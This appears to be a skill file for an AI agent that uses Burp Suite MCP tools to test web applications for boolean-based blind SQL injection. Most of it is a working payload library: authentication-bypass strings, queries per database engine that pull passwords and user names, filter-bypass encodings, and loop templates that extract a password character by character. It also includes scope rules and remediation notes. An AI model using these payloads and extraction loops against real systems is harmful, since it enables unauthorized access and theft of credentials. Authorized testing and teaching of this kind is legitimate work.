---
skill: boolean-based-sql-injection
name: Boolean-Based SQL Injection Testing
version: 1.0.0
category: injection
severity: critical
owasp: [A03:2021]
cwe: [CWE-89]
tags: [vapt, injection, sqli, boolean, blind]
mcp_tools: [send_http1_request, get_proxy_history, set_active_editor_contents, url_encode]
inputs: [target, endpoints, parameter]
outputs: [findings.json, poc/, evidence/]
---

# Boolean-Based SQL Injection

## Purpose
Confirm SQL injection via true/false predicates that produce observably
different responses — enabling data extraction without visible errors.

## When to Use
- Blind SQLi where a true predicate and a false predicate produce
  different responses (status, length, content, error).
- Login endpoints where invalid creds return one message and other
  inputs another.
- Search/filter endpoints where a valid predicate returns results and
  an invalid one returns an empty page.

## Preconditions & Signals
- Response differs between `' AND '1'='1` and `' AND '1'='2`.
- Response differs between `' AND 1=1--` and `' AND 1=2--`.
- Content length differs.
- Status code differs.
- Error message appears on one predicate.

## Agent Workflow
1. **Baseline** — send normal request, record status/length/body.
2. **True probe** — send `' AND '1'='1`; if response matches baseline,
   likely injected (predicate true, no effect).
3. **False probe** — send `' AND '1'='2`; if response differs, boolean
   oracle confirmed.
4. **Confirm** — repeat true/false 3 times; deltas must be consistent.
5. **Determine channel** — length / status / content / error / redirect.
6. **Extract** — char-by-char using substring predicate.
7. **Confirm** — extracted canary matches known value.
8. **Evidence** — true/false response pairs, length delta, extracted canary.

## Payload Library

**Basic true/false**
```
' AND '1'='1
' AND '1'='2
' OR '1'='1
' OR '1'='2
" AND "1"="1
" AND "1"="2
```

**Numeric context**
```
1 AND 1=1
1 AND 1=2
1' AND 1=1--
1' AND 1=2--
```

**Auth bypass**
```
' OR 1=1--
' OR '1'='1'--
admin'--
admin' OR '1'='1'--
admin' OR 'a'='a
```

**Boolean data exfil — MySQL**
```
' AND SUBSTRING((SELECT version()),1,1)='8'--
' AND (SELECT COUNT(*) FROM users)>0--
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE id=1)='a'--
' AND ASCII(SUBSTRING((SELECT password FROM users WHERE id=1),1,1))>64--
```

**Boolean data exfil — Postgres**
```
' AND SUBSTRING(version(),1,1)='1'--
' AND (SELECT COUNT(*) FROM pg_user)>0--
' AND (SELECT SUBSTRING(usename,1,1) FROM pg_user LIMIT 1)='p'--
' AND ASCII(SUBSTRING((SELECT usename FROM pg_user LIMIT 1),1,1))>64--
```

**Boolean data exfil — MSSQL**
```
' AND SUBSTRING(@@version,1,1)='M'--
' AND (SELECT COUNT(*) FROM sysusers)>0--
' AND (SELECT SUBSTRING(name,1,1) FROM sysusers WHERE name='dbo')='d'--
' AND ASCII(SUBSTRING((SELECT name FROM sysusers WHERE name='dbo'),1,1))>64--
```

**Boolean data exfil — Oracle**
```
' AND SUBSTR((SELECT banner FROM v$version),1,1)='O'--
' AND (SELECT COUNT(*) FROM all_users)>0--
' AND (SELECT SUBSTR(username,1,1) FROM all_users WHERE rownum=1)='S'--
```

**Boolean data exfil — SQLite**
```
' AND SUBSTR(sqlite_version(),1,1)='3'--
' AND (SELECT COUNT(*) FROM sqlite_master)>0--
' AND (SELECT SUBSTR(name,1,1) FROM sqlite_master LIMIT 1)='u'--
```

**Comparison operators (binary search)**
```
' AND ASCII(SUBSTRING((SELECT password FROM users WHERE id=1),1,1))>77--
' AND ASCII(SUBSTRING((SELECT password FROM users WHERE id=1),1,1))<78--
```

**Error-based boolean (defence bypass)**
```
' AND 1=(SELECT 1 FROM (SELECT 1) x WHERE 1=1)--
' AND 1=(SELECT 1 FROM (SELECT 1) x WHERE 1=2)--
```

**Extraction loop (agent template)**
```
for i in 1..40:
  for c in [a-z0-9_@.{}]:
    payload = f"' AND SUBSTRING((SELECT password FROM users WHERE id=1),{i},1)='{c}'--"
    if response_matches_true_baseline(payload):
      record c; break
```

**Binary search extraction (agent template)**
```
for i in 1..40:
  lo, hi = 32, 126
  while lo < hi:
    mid = (lo+hi)//2
    payload = f"' AND ASCII(SUBSTRING((SELECT password FROM users WHERE id=1),{i},1))>{mid}--"
    if response_matches_true_baseline(payload):
      lo = mid+1
    else:
      hi = mid
  record chr(lo)
```

**Filter bypass**
```
'/**/AND/**/'1'='1
' aNd '1'='1
' AND CHAR(49)=CHAR(49)--
' AND 0x31=0x31--
' AND UNHEX('31')=UNHEX('31')--
' AND '1' LIKE '1'--
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| True/false predicate → different response | Boolean blind confirmed |
| Consistent delta across 3 samples | Confirmed |
| Extracted canary matches DB | Exploitation confirmed |
| Only length differs | Confirmed (length oracle) |
| Only status differs | Confirmed (status oracle) |

## False Positives
- Response differs due to caching (send with cache-buster).
- Response differs due to random content (ads, timestamps) — mask in
  diff; use structural comparison.
- WAF differs on certain payloads — test with benign payloads.
- Network jitter → require repeat and consistency.

## Burp MCP Hooks
- `send_http1_request` for each predicate; capture response length/status.
- `get_proxy_history` for baseline comparison.
- `set_active_editor_contents` + Intruder/Turbo Intruder for extraction
  loops.
- `url_encode` for encoding payloads.

## Reporting
Endpoint, parameter, oracle channel, payloads, true/false response pairs,
extracted canary, DBMS, impact, CVSS (critical).

## Remediation
- Parameterised queries.
- Least-privilege DB user.
- Suppress errors.
- Rate limit.

## Safety & Rules
- Authorized scope only.
- Extract only a canary.
- No `DROP`/`DELETE`/`UPDATE`/`INSERT`.
- Rate-limit extraction loops.
- Stop at proof.
- Log every request.

## References
- OWASP: "Blind SQL Injection"
- CWE-89
- PortSwigger: "Boolean-based SQL injection"